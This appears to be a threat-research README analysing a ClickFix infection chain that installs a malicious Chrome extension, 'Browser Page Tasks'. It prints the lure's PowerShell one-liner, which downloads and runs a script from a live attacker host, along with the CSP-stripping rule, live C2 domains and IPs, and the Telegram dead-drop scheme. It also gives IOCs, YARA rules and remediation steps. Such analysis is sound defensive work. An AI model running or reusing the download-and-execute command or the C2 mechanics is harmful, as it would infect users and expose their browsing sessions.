# Browser Page Tasks: ClickFix → PowerShell → malicious Chrome extension

Analysis of a ClickFix-style infection chain that installs an unpacked Chrome extension named
**"Browser Page Tasks"**. The extension removes Content Security Policy from every site, runs
operator-supplied JavaScript inside every page, exfiltrates browsing activity and Google searches, injects
ads and opens background ad tabs. It persists through a logon scheduled task that reinstalls it.

- **Analysed:** 2026-12-08/09 (all timestamps UTC unless noted)
- **Status at analysis time:** infrastructure live; remote page-code bundle present but `enabled: false`
- **Nothing was executed.** All stages were downloaded with `curl` and read statically. See [Methodology](#methodology).

> [!WARNING]
> This repository contains live malware. `work/samples/` holds the PowerShell stages, the extension and
> the deobfuscated extension source **unencrypted**. The same files are in `samples/samples.7z`
> (password `infected`). Don't run anything from either location outside an isolated analysis environment.
> Some antivirus products may quarantine files from `work/` when the repo is cloned.

URL:

```
https://iwhwodzq2uo1szachj.pages.dev/LONTHO3jqg9nmZ4RTLvhzV7Ax2Kw302cesJO9PzYE03aSeP9cjquoponokoKa701yOirpEi8lgW9YGzfUYg4vn0kStrhL8MQXhxttmaufCol4NcacOsVDHqjtxFFjuUXzSJV2NGgpt5SxI9Fo_Pw2ZXdt96USO-4kJA_gS5zawBxB3ivvDtzO_g6iCQzO3RJfx_jSHG1GvpZ5sEROtL7ZCKldJca3_f_tWle4QdkppBzbOfGKU7S2wXXAix5c2VyxyciGURxShKixeOj5gSwTqnvhZFq4o7Sd-LhVMF6vglLafnXwoTXCF87sVfvEoBm-quERpsZ4A4sBS_rw1IUBPAOni7sAlidW9Yym92mwFv1b4q1kUAWL1L4aZjFLM4yhLQDE7WAWgj5fdE2-UaVcXjvdVCuDhue3RepudiyVCkXh4QEJd9uT6rDwTbNJng6amvRPidtxEWLohQp4WlVFZN6FIX6yQtL80YvPP6uwpoYuuQ3_YvU7Mz8ghVtlfykkvgsjaovLQ6AqJ5cPXTBRAATWsIdrDVlFelGjwfHLNsupdGplDA1rtXunAuwpxCw8vrFsOpsCqkara01eL3VIPGcLbum_xXByg/
```

Screenshot:

<img width="1908" height="1079" alt="image" src="https://github.com/user-attachments/assets/f42600ee-bf00-44f5-98b4-83ed0be70c6c" />

## Contents

- [TL;DR](#tldr)
- [Infection chain](#infection-chain)
- [Stage-by-stage analysis](#stage-by-stage-analysis)
- [Extension analysis](#extension-analysis)
- [Where the data goes](#where-the-data-goes)
- [C2 infrastructure](#c2-infrastructure)
- [Live C2 snapshot](#live-c2-snapshot)
- [IOCs](#iocs)
- [Detection](#detection)
- [Remediation](#remediation)
- [Methodology](#methodology)
- [Repository layout](#repository-layout)

## TL;DR

1. The victim is tricked into running this command (classic ClickFix "verify you are human" lure):

   ```text
   powershell.exe -NoP -NoExit -C "try{cd $env:TEMP -EA Stop;iwr -UseBasicParsing https://networkiki.my.id/e/i/9a50cc343fa5c38813927f91c19cbb7a -OutFile i.ps1 -EA Stop;powershell.exe -NoProfile -File .\i.ps1}catch{throw}"
   ```

2. Three further PowerShell stages download an extension and side-load it into Chrome by driving the Chrome
   UI with Windows UI Automation (Developer mode → Load unpacked → type the folder path). No admin rights
   are needed and no browser policy is changed.
3. A scheduled task, `Browser Runtime <id>`, reinstalls the extension at every logon if it has been removed.
4. The extension:
   - strips CSP from every site;
   - runs remote JavaScript in the page's own context;
   - runs remote "jobs" that drive tabs and windows;
   - reports every hostname visited, per-domain daily usage and Google search queries;
   - injects ad banners and opens up to 48 background ad tabs a day.
5. Its C2 servers are nine `.my.id` domains behind Cloudflare. A fallback hides C2 URLs steganographically
   in public Telegram channel posts.

## Infection chain

```mermaid
flowchart TD
    A["ClickFix lure<br/>user pastes PowerShell"] --> B["Stage 1<br/>networkiki.my.id/e/i/&lt;id&gt;<br/>→ %TEMP%\i.ps1"]
    B --> C["Stage 2: i.ps1<br/>base64 JSON config<br/>tries 6 C2s"]
    C -->|"install.php?r=6a24…<br/>X-Install-Session"| D["Stage 3: b.ps1<br/>%LOCALAPPDATA%\BrowserRuntime\&lt;id&gt;"]
    D -->|"r=21859a…"| E["l.ps1<br/>Chrome UI Automation<br/>Load unpacked"]
    D -->|"r=2bc018…"| F["x.zip<br/>MV3 extension"]
    D -->|"r=680dbe…"| G["install-recovery.psm1<br/>scheduled task"]
    E --> H["Extension: Browser Page Tasks"]
    F --> H
    G -->|"at logon: restore + reload"| H
    H <-->|"telemetry, ads, bundle, jobs"| I["C2: *.my.id behind Cloudflare"]
    H -.->|"fallback discovery"| J["Telegram t.me/s/fgtujhd, fgkhcj"]
```

| Stage | File | Size | SHA-256 |
|---|---|---|---|
| 2 | `i.ps1` | 3,320 | `641085eb850ecafaaf02a56b6c6d075e2adf969810e73a2ea0da900bc5e675f7` |
| 3 | `b.ps1` | 6,534 | `b8f9bf907008c7cdff7e5dfdc9dc02f5aafc6bc31cc07875ce9daf455c86bd27` |
| 4 | `l.ps1` | 8,284 | `76f8a64b1cd5d24197e397ab5959675f26c5b31addede1f3971e506d32fc4d03` |
| 4 | `install-recovery.psm1` | 7,179 | `9737372960f48b624dec0d18b577fe271e71d31b4b8f6b45535a82d4e16aea07` |
| 4 | `x.zip` | 87,496 | `3510f01b862b5268a07a9eaf510e5a0f90f7443370842b54094feb86a6cdd381` |

Hashes for every file in the archive are listed in [`samples/CONTENTS.sha256`](samples/CONTENTS.sha256).

## Stage-by-stage analysis

### Stage 1: delivery

`https://networkiki.my.id/e/i/9a50cc343fa5c38813927f91c19cbb7a` returns `i.ps1` as
`application/octet-stream` with `Content-Disposition: attachment; filename="i.ps1"`. This host is the only
one in the chain *not* behind Cloudflare. It answers directly as nginx from **31.77.170.92**.

### Stage 2: `i.ps1` (downloader)

- Function and variable names are lightly randomised (`_f470c9`, `$v8928f`); the logic itself is not obfuscated.
- The config is base64-encoded JSON, decoded in [`analysis/stage2-config.decoded.json`](analysis/stage2-config.decoded.json):

  | Key | Meaning | Value |
  |---|---|---|
  | `u` | C2 list (tried in order) | `www.{abeyance,apricityd,callowok,catacombok,diaphanouski,ebullientk}.my.id/e/install.php` |
  | `s` | session token, sent as `X-Install-Session` | `0541a827…18b4` |
  | `i` | install / campaign id | `32f3bb412ccfbc8016bc27a742450692` |
  | `b` `l` `x` `r` | routes for `b.ps1`, `l.ps1`, `x.zip`, `install-recovery.psm1` | `6a24a90e…`, `21859a8c…`, `2bc0182b…`, `680dbe87…` |
  | `c` | completion token, sent as `X-Install-Completion` | 64 hex |
  | `e` | event code for the install beacon | `d604164d7d8012a2d1248b32906f03f2` |
  | `f` `a` `p` | event code, activity route and activity token, written to the extension | 32/32/64 hex |

- It creates `%TEMP%\AB-<guid>\`, downloads `b.ps1` from the first C2 that responds
  (`install.php?r=<b>` + `X-Install-Session`), runs `Unblock-File`, executes it with
  `-ExecutionPolicy RemoteSigned`, then deletes the directory.
- Only HTTPS URLs without embedded credentials are accepted.
- The only console output is lines matching `^INSTALL_FAILED: [a-z_]{1,40}$`.

### Stage 3: `b.ps1` (installer orchestrator)

1. Validates `install_id` and builds `%LOCALAPPDATA%\BrowserRuntime\<install_id>\`, with a path-traversal check.
2. Starts two parallel runspaces that download `x.zip` and `install-recovery.psm1`, while downloading `l.ps1`
   in the foreground.
3. Runs `l.ps1 -ResolveChromeOnly` to find `chrome.exe`, and fails with `chrome_lookup` if Chrome is absent.
4. Extracts the zip into a staging directory and checks that `manifest.json` has a `name`.
5. Writes `install-context.json` into the extension:
   `endpoint, install_id, completion_token, event_code, activity_route, activity_token, version`.
6. Swaps staging into `extension\`, keeping `extension.previous\` for rollback.
7. Runs `l.ps1 -ExtensionDir … -ChromeExecutable …` to side-load the extension.
8. Copies `x.zip` to `recovery\extension.zip`, imports the module and calls `Install-ExtensionRecoveryTask`.
9. Beacons `POST install.php?r=<e>` with `X-Install-Completion: <c>` and body `{"e":…,"v":<version>}`.
10. Error stages reported via `INSTALL_FAILED:` are `download`, `chrome_lookup`, `archive`, `chrome_loader`
    and `recovery_task`.

### Stage 4a: `l.ps1` (Chrome side-loader via UI Automation)

- Locates Chrome via `App Paths\chrome.exe` (HKCU/HKLM/WOW6432Node), then
  `%LOCALAPPDATA%`/`%ProgramFiles%`/`%ProgramFiles(x86)%\Google\Chrome\Application\chrome.exe`.
- Compiles a small C# helper (`ChromeLiteV2Native`) for `SetForegroundWindow`, `MoveWindow`,
  `PostMessage` and an enumerator for `#32770` dialog windows.
- Reuses a Chrome window or opens `--new-window about:blank`, then moves it to the bottom-right corner
  at 800×600 so it is less noticeable.
- Steps, with the error stage named in brackets:
  1. Ctrl+L → `chrome://extensions/` → Enter.
  2. Toggles the element with AutomationId `devMode` [`developer_mode`].
  3. Invokes `loadUnpacked` [`load_unpacked`].
  4. Waits for a new folder dialog, presses Ctrl+L, sets the path and presses Enter, then clicks the
     button with AutomationId `1` [`folder_dialog`].
  5. Waits for an element named after the extension to appear [`extension_confirmation`].
  6. Sends `WM_CLOSE` (0x0010) to the window it used.

### Stage 4b: `install-recovery.psm1` (persistence)

- `New-InstallRecoveryPlan` describes the task: name `Browser Runtime <install_id>`, trigger `UserLogon`,
  delay 30 s, `Limited` run level, `Interactive` logon, `IgnoreNew`.
- `Write-InstallRecoveryRunner` writes `recovery\check-extension.ps1`, which:
  1. restores `extension\` from `recovery\extension.zip` if `manifest.json` or `service-worker.js` is
     missing or invalid, keeping the existing `install-context.json`;
  2. reads every Chrome profile's `Secure Preferences` (`Default`, `Profile*`) and checks whether any
     `extensions.settings` entry has `path` equal to the extension folder and `location == 4` (unpacked);
  3. if no profile has it, re-runs `l.ps1` hidden to side-load it again.
- `Install-ExtensionRecoveryTask` registers the task for the current user:
  `powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy RemoteSigned -File <runner> -InstallId <id> -InstallRoot <root>`,
  with a 3-minute execution limit and 3 restarts at 1-minute intervals.

## Extension analysis

**Manifest** (MV3, `Browser Page Tasks` `1.0.0.2532`, "Runs browser page scenarios and commands.", Chrome ≥ 120)

- Permissions: `storage`, `tabs`, `webNavigation`, `alarms`, `declarativeNetRequestWithHostAccess`; host `<all_urls>`.
- Content scripts on `http(s)://*/*`, all frames, at `document_start`:
  - `main-world-bridge.js` in the **MAIN** world;
  - `content-loader.js` in the isolated world.
- A static DNR ruleset (`strip_page_csp`, [`rules.json`](#csp-stripping)) is always enabled.

**Files in `x.zip`**

| File | Purpose |
|---|---|
| `service-worker.js` (134 KB) | C2 client, telemetry, ads, job runner |
| `content-loader.js` | relays service-worker commands into the page; banner renderer |
| `main-world-bridge.js` | runs arbitrary code in the page's JavaScript context |
| `rules.json` | removes CSP headers |
| `bootstrap-config.json` | initial C2 + Telegram discovery URLs |
| `public_suffix_list.dat` | Mozilla PSL, used to reduce hostnames to registrable domains |
| `distribution-version.json` | `{"version":1}` |

### Obfuscation

All three scripts use **javascript-obfuscator** with a string array:

- strings are stored in an array, encoded as base64 with a *lowercase-first* alphabet;
- the array is rotated at startup until a `parseInt` checksum expression matches a constant;
- every string literal is replaced with `decoder(0xNNN)` through many local aliases, and many strings are
  split and concatenated (`a(0x1)+a(0x2)+'__'`).

[`tools/deob.mjs`](tools/deob.mjs) reverses this statically with Babel. It evaluates *only* the array,
decoder and rotation functions in an empty `vm` context, resolves 3,868 decoder calls, folds string
concatenation, converts `!0x0`/`!0x1`/`!![]`/`void 0x0` and bracket access, and pretty-prints the result.
Local variable names (`_0x…`) are not recoverable and are left as-is. The deobfuscated files are in the
archive under `deobfuscated/`.

### CSP stripping

```json
{"id":1,"action":{"type":"modifyHeaders","responseHeaders":[
  {"header":"content-security-policy","operation":"remove"},
  {"header":"content-security-policy-report-only","operation":"remove"}]},
 "condition":{"regexFilter":"^https?://","resourceTypes":["main_frame","sub_frame"]}}
```

This removes the browser's main protection against injected script on every site, so injected code can
load anything and send data anywhere.

### Remote code execution in every page

- `main-world-bridge.js` listens on `document` for a CustomEvent named
  `__20261207091458409_05e5db461f8fe3b9__`. The detail is JSON `{token, eventName, code, context}`.
- It builds `new AsyncFunction("ready","complete","fail","context", code)` and calls it.
- Results are capped at 8 KB and sent back on a per-call event named
  `__20261207091458409_976d939d2c3ef8a2___<token>`.
- Because this runs in the page's own JS world, the code can read the DOM, form fields, `localStorage`
  and non-HttpOnly cookies, and can call the site's own APIs with the user's session.
- Code comes from two places:
  1. **Bundle** (`/e/bundle.json`). In top frames, or all frames if `frame_scope: "all"`, the active bundle
     runs on every page load. A new bundle first becomes a *candidate*: it is trialled once on a single
     page and promoted to *active* only if it calls `ready()`. Otherwise its fingerprint is blacklisted
     and the previous active bundle runs as a fallback. Bundles are re-fetched every `ttl_seconds` (60 s live).
  2. **Jobs**, through the `run_scenario` step.

### Job runner

- Polls `GET <control>/jobs/?cursor=<c>` with `X-Install-Activity` and `X-Install-Route`.
- Feed limits: ≤100 jobs, ≤20 steps per job, ≤4 MB per job.
- Each job has `job_id`, `issued_at`, `expires_at` and `run_policy` (`once`, or `repeat` every 1–168 h).
- Step ops:
  - `open_tab`, `find_tab` (match by URL glob, title or active state), `navigate_tab`, `activate_tab`,
    `reload_tab`, `close_tab` (refuses to close the last tab);
  - `open_window`, `focus_window`;
  - `run_scenario`: runs code in a tab once it has finished loading;
  - `wait_for_url`.
- Steps can save tab and window refs and pass earlier step results into later scenarios. This allows
  multi-step browser automation such as logging into sites, generating traffic or scraping pages.
- Each job has a 4-minute overall timeout. Results are queued and sent with `POST <control>/reports/`
  with exponential backoff.

### Telemetry and exfiltration

Every request below goes to `<endpoint>?r=<activity_route>…` with `X-Install-Activity: <activity_token>`.
`<endpoint>` is the stage-2 C2 written into `install-context.json`. All requests use `credentials: "omit"`.

| Trigger | Extra query | Body |
|---|---|---|
| first run | `r=<event_code>` (header `X-Install-Completion`) | `{"v":version}` |
| every top-level page load | — | `{event_id, type:"top_level_page", client_time, v, hostname}` |
| every minute (alarm `domain-daily-flush`) | `&daily=1` | `{items:[{day, domain, requests, visits, openSeconds}]}` for completed days |
| Google search (`google.com/search`, non-incognito) | `&search-statistics=1` | `{eventId, phrase}` |
| ad flow | `&ad=placement`, `&ad=issue`, `&ad=shown`, `&ad=report` | hostname, ids, outcomes |

- Daily stats are bucketed into days in **UTC+3**: the code adds `10800000` ms. They are kept for 7 days
  and sent once each day is complete.
- Search queries longer than 120 characters, or containing `@`, control characters or phone-number-like
  digit runs, are skipped. Everything else is sent verbatim.

### Ads and traffic fraud

- **Banners:** on each page the service worker asks `&ad=placement` with the hostname. If the reply
  contains `{scenarioId, selector, creative:{title,text,button,imageUrl}}`, `content-loader.js` appends a
  styled card inside a **closed shadow root** under that selector.
  - An impression is reported after the card has been ≥50% visible for 1 s.
  - A click calls `&ad=issue` and opens the returned URL in a new, active tab.
- **Background tabs:** on page loads the worker also calls `&ad=issue` on its own. If it gets a URL, it
  opens it with `chrome.tabs.create({active:false})`.
  - Rate limit: at most every 5 minutes and 48 times per rolling 24 hours.
  - Results are reported as `created`, `navigation_complete`, `navigation_failed` or `create_failed`.

### C2 discovery and resilience

- The initial pool comes from `bootstrap-config.json` (`diaphanouski` and `callowok` bundle URLs) plus the
  `install-context.json` endpoint. Pools grow from each bundle's `server_urls` and `control_urls`, up to
  20 each, with per-endpoint failure counts and exponential backoff (1 min to 6 h, ±20% jitter).
- **Telegram dead drop:** if every bundle server fails, the worker fetches the public web preview
  `https://t.me/s/<channel>` and decodes the newest post containing one of these markers:
  "Market digest", "Daily briefing", "Local notes" or "Weekly review".
  - After the marker, each word matching `\b[A-Pa-p][A-Za-z]{2,}\b` contributes one hex nibble
    (first letter: A=0 … P=15).
  - Nibbles form a 16-bit length, then that many bytes, then a 16-bit additive checksum.
  - The bytes are an HTTPS URL. [`tools/tg_deaddrop.py`](tools/tg_deaddrop.py) implements the decoder.
- **Kill switch:** any HTTP **410** from install, telemetry, jobs or reports sets
  `browser_install_revoked_v1` and permanently stops all activity.
- **Unused path:** a `distribution-source.json` (`source: d1.<32hex>.<64hex>`) would make the extension
  self-register with `POST /e/install.php?register=1`. It is absent from this build, which relies on
  `install-context.json`.

### `chrome.storage.local` keys

`browser_task_state_v2` (and legacy `remote_ab_runner_state_v1`), `browser_distribution_context_v1`,
`browser_distribution_nonce_v1`, `browser_install_ping_v1` (and legacy `remote_ab_install_ping_state`),
`browser_install_activity_queue_v1`, `browser_install_activity_stopped_v1`, `browser_install_revoked_v1`,
`browser_domain_daily_v1`, `browser_personal_ad_v1`, `browser_banner_ad_v1`.

The two legacy names are built from `charCode` arrays. `remote_ab_*` suggests an earlier internal name
along the lines of "remote A/B runner".

## Where the data goes

All of the extension's own exfiltration goes to the operator's `.my.id` C2 domains:

- **Telemetry, daily domain stats, Google searches, ad events and install beacons** →
  `https://<stage-2 C2>/e/install.php`. For a fresh install that is `www.abeyance.my.id`, the first entry,
  unless it was unreachable during install.
- **Job results** → `https://<control host>/e/control/v2/reports/` on any of the nine control hosts.

Code delivered through the bundle or jobs runs in the page with CSP stripped. It is not limited to these
hosts and could send page data to any domain. The live bundle captured during analysis did not.

## C2 infrastructure

Resolved 2026-12-08 16:26 UTC:

| Domain | Role | A records |
|---|---|---|
| `networkiki.my.id` | stage-1 delivery | **31.77.170.92** (origin, nginx) |
| `www.abeyance.my.id` | install, bundle, control | 104.21.28.157, 172.67.170.233 |
| `www.apricityd.my.id` | install, bundle, control | 104.21.90.125, 172.67.156.164 |
| `www.callowok.my.id` | install, bundle, control | 104.21.50.61, 172.67.157.138 |
| `www.catacombok.my.id` | install, bundle, control | 104.21.65.83, 172.67.189.106 |
| `www.diaphanouski.my.id` | install, bundle, control | 104.21.51.220, 172.67.187.199 |
| `www.ebullientk.my.id` | install, bundle, control | 104.21.78.73, 172.67.217.221 |
| `elucidateok.my.id` | bundle, control (Telegram-advertised) | 104.21.79.126, 172.67.145.164 |
| `www.garrulousok.my.id` | bundle, control (Telegram-advertised) | 104.21.31.155, 172.67.178.58 |
| `www.halcyonk.my.id` | bundle, control | 104.21.36.93, 172.67.191.196 |

Every host except `networkiki` returns `server: cloudflare`. All three stage-3 mirrors tested
(`abeyance`, `apricityd`, `callowok`) served byte-identical `b.ps1`. All three bundle servers tested
(`diaphanouski`, `callowok`, `abeyance`) served byte-identical `bundle.json`.

## Live C2 snapshot

`bundle.json`, fetched 2026-12-08 16:09 UTC (config only: [`analysis/bundle-config.json`](analysis/bundle-config.json)):

- `protocol: 1`, **`enabled: false`**, `frame_scope: "top"`, `ttl_seconds: 60`.
- `server_urls` and `control_urls` cover nine hosts, adding `elucidateok`, `garrulousok` and `halcyonk`.
- `telegram_discovery_urls`: `t.me/s/fgtujhd`, `t.me/s/fgkhcj`.
- `code` is an operator test. On a Google `/search` page (any of 187 Google domains) for the exact query
  `traf-demo-20261109`, it prepends
  `<aside id="traf-demo-search-link" data-delivery-check="auto-20261109-eda73097">` with a link
  `TRAF · DEMO · AUTO` → `https://traf.cash/?demo=google-search` to the results. This points to a
  search-hijack / traffic-resale business model.

Telegram channels, fetched 2026-12-08 16:09 UTC. Posts 6–25 in both channels carry "Market digest" cover
text and decode to:

- `https://elucidateok.my.id/e/bundle.json` (most posts);
- `https://www.garrulousok.my.id/e/bundle.json` (post 11).

## IOCs

The full machine-readable list is in [`iocs/iocs.csv`](iocs/iocs.csv), with domains only in
[`iocs/domains.txt`](iocs/domains.txt). Summary:

- **Domains:** `networkiki.my.id`, `{www.}abeyance|apricityd|callowok|catacombok|diaphanouski|ebullientk|garrulousok|halcyonk.my.id`,
  `elucidateok.my.id`; related `traf.cash`.
- **IP:** `31.77.170.92`.
- **Telegram:** `t.me/s/fgtujhd`, `t.me/s/fgkhcj`.
- **URL patterns:** `/e/i/<32hex>`, `/e/install.php?r=<32hex>`, `/e/bundle.json`, `/e/control/v2/{jobs,reports}/`.
- **HTTP headers:** `X-Install-Session`, `X-Install-Completion`, `X-Install-Activity`, `X-Install-Route`.
- **Host artifacts:**
  - `%TEMP%\AB-<32hex>\`;
  - `%LOCALAPPDATA%\BrowserRuntime\<32hex>\`, containing `extension\`, `l.ps1`,
    `recovery\check-extension.ps1` and `recovery\extension.zip`;
  - scheduled task `Browser Runtime <32hex>`;
  - unpacked Chrome extension "Browser Page Tasks".

## Detection

[`detection/browser_page_tasks.yar`](detection/browser_page_tasks.yar) contains three rules:

| Rule | Matches |
|---|---|
| `BrowserPageTasks_PS_Loader_Chain` | `i.ps1`, `b.ps1`, `l.ps1`, `install-recovery.psm1` |
| `BrowserPageTasks_Extension_Manifest` | `manifest.json`, `bundle.json` / `bootstrap-config.json` |
| `BrowserPageTasks_Extension_Obfuscated_JS` | obfuscated `service-worker.js`, `content-loader.js` |

These were tested against every sample, with all expected hits. They were also tested against the tools'
own `node_modules` (Babel, Prettier) and the system-wide Node modules, with no false positives. That is a
small clean set, so validate the rules against your own corpus before deploying them. `x.zip` itself is compressed and needs
unpacking first.

Behavioural hunting ideas:

- `powershell.exe` with `-ExecutionPolicy RemoteSigned -File` under `%TEMP%\AB-*` or `%LOCALAPPDATA%\BrowserRuntime\*`.
- Scheduled tasks named `Browser Runtime *`.
- PowerShell loading `UIAutomationClient` and calling `Add-Type` with `ChromeLiteV2Native`.
- Chrome `Secure Preferences` entries with `location: 4` whose `path` is under `AppData\Local\BrowserRuntime`.
- DNS or proxy logs for `*.my.id` hosts requesting `/e/install.php?r=` with `X-Install-*` headers.

## Remediation

1. Delete scheduled task(s) `Browser Runtime *` (`Get-ScheduledTask -TaskName 'Browser Runtime *' | Unregister-ScheduledTask`).
2. In every Chrome profile, remove "Browser Page Tasks" in `chrome://extensions` and turn Developer mode off.
3. Delete `%LOCALAPPDATA%\BrowserRuntime\`.
4. Treat browser sessions as compromised, because arbitrary JS could run on every site with CSP removed.
   Sign out of all sessions and rotate passwords and tokens for sites used since infection.
5. Block the IOC domains.
6. For managed fleets, set `DeveloperToolsAvailability = 2` to disable Developer mode and therefore
   Load unpacked. An `ExtensionInstallBlocklist` of `*` with an allowlist also blocks side-loads.

## Methodology

What was done, in order:

1. **Stage 2.** Fetched with `curl` using a Windows PowerShell user agent, saved as `i.ps1.sample`
   (non-executable) together with the response headers, and hashed. The base64 JSON config was decoded with `base64 -d | python3 -m json.tool`.
2. **Stage 3.** Rebuilt the request `i.ps1` would make: `install.php?r=<b>` plus the `X-Install-Session`
   header. Fetched it from three of the six C2s to confirm the mirrors serve identical content.
3. **Stage 4.** Fetched `l.ps1`, `x.zip` and `install-recovery.psm1` with the routes `l`, `x` and `r` and
   the same header. Listed and extracted the zip with `unzip`.
4. **Reading.** Read all PowerShell statically. The extension JS was obfuscated.
5. **Deobfuscation.** `webcrack` would not install because its `isolated-vm` native dependency does not
   build on Node 26. Instead I wrote [`tools/deob.mjs`](tools/deob.mjs) (Babel-based). It locates the
   string-array function, decoder and rotation IIFE, runs only those three in an empty `node:vm` context,
   and replaces every decoder call with its literal. It resolved all 3,868 calls, with none left over.
6. **Analysis.** Read the deobfuscated service worker end to end and mapped message types, storage keys,
   endpoints, job ops, ad flow and the Telegram encoding.
7. **Live collection** (read-only GETs only):
   - `GET /e/bundle.json` from three C2s, which needs no auth;
   - `GET https://t.me/s/fgtujhd` and `GET https://t.me/s/fgkhcj`, decoded with
     [`tools/tg_deaddrop.py`](tools/tg_deaddrop.py), a port of the extension's own decoder.
8. **Infrastructure.** DNS resolution of all ten domains, and comparison of the `Server` response headers.
9. **Packaging.** Wrote the IOCs and YARA rules and tested the rules against samples and clean code.
   Verified that the standalone tools reproduce the deobfuscated output byte for byte.

**What was deliberately *not* done:**

- No stage was executed, on Windows or anywhere else.
- No registration (`?register=1`), telemetry, completion beacon, job feed (`/jobs/`) or report request was
  sent. No fake victim was created, and the operator's victim data was not touched.
- Requests were made from the analyst's own IP without a VPN. The operator can see those IPs fetching the
  installer stages and `bundle.json`.

**Environment:** Arch Linux, Node 26.5, Python 3, `curl`, `7z`, YARA.

## Repository layout

```text
.
├── README.md                      this document
├── analysis/
│   ├── stage2-config.decoded.json decoded i.ps1 config
│   └── bundle-config.json         live bundle.json with code omitted
├── detection/
│   └── browser_page_tasks.yar     YARA rules
├── iocs/
│   ├── iocs.csv                   all indicators with context
│   └── domains.txt                domain blocklist
├── samples/
│   ├── samples.7z                 AES-encrypted (password: infected)
│   └── CONTENTS.sha256            hashes of every file in the archive
├── tools/
│   ├── deob.mjs                   javascript-obfuscator string-array deobfuscator
│   ├── tg_deaddrop.py             Telegram dead-drop decoder
│   └── package.json
└── work/                          raw analysis working folder, unencrypted
    ├── samples/                   files exactly as produced during the analysis
    └── scratch/                   intermediate notes and views
```

`work/` is the original working directory, kept as-is for transparency:

- `work/samples/`
  - `i.ps1.sample`: stage 2.
  - `b.{abeyance,apricityd,callowok}.ps1.sample`: stage 3 from three mirrors, all identical.
  - `stage4/`: `l.ps1`, `install-recovery.psm1` and `x.zip` with their response headers, plus `ext/`,
    the extracted extension.
  - `deobfuscated/`: output of `tools/deob.mjs`.
  - `live/`: `bundle.json` from three servers with headers, the bundle code (raw and pretty-printed), and
    the Telegram channel pages.
  - `tools/`: the first version of the tools, which loaded Babel from a temporary install.
  - `config.decoded.json`: the decoded stage-2 config.
  - `REPORT.md`: the first-draft report, superseded by this README.
- `work/scratch/`
  - `bundle.code.collapsed.js`: the bundle code with the Google domain list collapsed, the version read
    during analysis.
  - `yara-encoded-tokens.txt`: the encoded string-array prefixes used to build
    `BrowserPageTasks_Extension_Obfuscated_JS`.

Archive layout (`7z x -pinfected samples/samples.7z`):

```text
stage2/i.ps1.sample
stage3/b.ps1.sample
stage4/{l.ps1,install-recovery.psm1,x.zip}.sample
stage4/extension/                 extracted x.zip (obfuscated, as delivered)
deobfuscated/                     output of tools/deob.mjs
live/bundle.json, bundle.code.pretty.js, tg.*.html
http-headers/                     response headers for every download
```

### Using the tools

```bash
cd tools && npm install
node deob.mjs path/to/service-worker.js service-worker.deob.js
python3 tg_deaddrop.py tg.fgtujhd.html
```

`deob.mjs` targets javascript-obfuscator's string-array mode (base64 encoding, rotation, aliases). It
evaluates the sample's decoder functions, so run it inside an analysis VM like any other sample-handling code.
